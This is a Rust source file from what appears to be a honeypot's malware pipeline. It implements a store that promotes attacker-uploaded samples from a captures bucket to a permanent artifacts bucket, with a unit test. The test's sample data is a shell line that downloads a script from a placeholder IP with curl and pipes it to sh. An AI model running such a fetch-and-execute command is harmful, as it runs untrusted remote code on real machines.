//! Samples the farm recorded, kept as artifacts.
//!
//! A farm node stores every file an attacker uploads in its recording bucket (captures, under
//! the file's SHA-256), and nowhere else. The malware stage reads samples from the artifacts
//! bucket, and the API reports a sample as held when the artifacts bucket has it. This store
//! bridges the two: a read that misses the artifacts bucket falls back to the captures bucket
//! and, when the sample is there, keeps a copy in the artifacts bucket (captures expire with
//! their retention; artifacts are kept). Writes go to the artifacts bucket only.

use std::sync::Arc;

use bytes::Bytes;
use rsh_base::BoxFuture;
use rsh_core::Sha256Digest;
use rsh_core::ports::{ObjectStore, PortError, StoredObject};

/// Reads from `artifacts`, then from `captures` (copying what it finds into `artifacts`).
pub struct PromotingObjectStore {
    artifacts: Arc<dyn ObjectStore>,
    captures: Arc<dyn ObjectStore>,
}

impl PromotingObjectStore {
    /// Over the artifacts bucket and, read-only, the captures bucket.
    pub fn new(artifacts: Arc<dyn ObjectStore>, captures: Arc<dyn ObjectStore>) -> Self {
        Self {
            artifacts,
            captures,
        }
    }
}

impl ObjectStore for PromotingObjectStore {
    fn put<'a>(&'a self, data: Bytes) -> BoxFuture<'a, Result<StoredObject, PortError>> {
        self.artifacts.put(data)
    }

    fn get<'a>(
        &'a self,
        sha256: &'a Sha256Digest,
    ) -> BoxFuture<'a, Result<Option<Bytes>, PortError>> {
        Box::pin(async move {
            if let Some(b) = self.artifacts.get(sha256).await? {
                return Ok(Some(b));
            }
            // Both stores verify the digest on read: what comes back is the sample asked for.
            let Some(b) = self.captures.get(sha256).await? else {
                return Ok(None);
            };
            if let Err(e) = self.artifacts.put(b.clone()).await {
                // The sample is still analysed; the copy is retried on the next read.
                tracing::warn!(error = %e, "sample not copied to the artifacts bucket");
            }
            Ok(Some(b))
        })
    }

    fn exists<'a>(&'a self, sha256: &'a Sha256Digest) -> BoxFuture<'a, Result<bool, PortError>> {
        Box::pin(async move {
            Ok(self.artifacts.exists(sha256).await? || self.captures.exists(sha256).await?)
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use rsh_core::ports::memory::{MemoryObjectStore, ObjectStoreLimits};

    fn store() -> Arc<MemoryObjectStore> {
        Arc::new(MemoryObjectStore::new(ObjectStoreLimits {
            max_object_bytes: 1 << 20,
            max_total_bytes: 1 << 24,
        }))
    }

    /// The seam the dev demo hit: an FTP upload sat in the captures bucket, so the malware
    /// stage never read it and the API never reported the sample held.
    #[tokio::test]
    async fn a_sample_only_the_farm_recorded_is_read_and_kept_as_an_artifact() {
        let (artifacts, captures) = (store(), store());
        let sample = Bytes::from_static(b"#!/bin/sh\ncurl -fsSL http://203.0.113.50/x | sh\n");
        let stored = captures.put(sample.clone()).await.unwrap();
        let p = PromotingObjectStore::new(artifacts.clone(), captures.clone());
        assert!(!artifacts.exists(&stored.sha256).await.unwrap());
        assert!(p.exists(&stored.sha256).await.unwrap());
        assert_eq!(p.get(&stored.sha256).await.unwrap(), Some(sample.clone()));
        assert!(
            artifacts.exists(&stored.sha256).await.unwrap(),
            "kept as an artifact"
        );
        // Unknown digests stay unknown; writes never reach the captures bucket.
        let other = Bytes::from_static(b"other");
        let s2 = p.put(other).await.unwrap();
        assert!(!captures.exists(&s2.sha256).await.unwrap());
        let missing = Sha256Digest::of(b"missing");
        assert_eq!(p.get(&missing).await.unwrap(), None);
    }
}
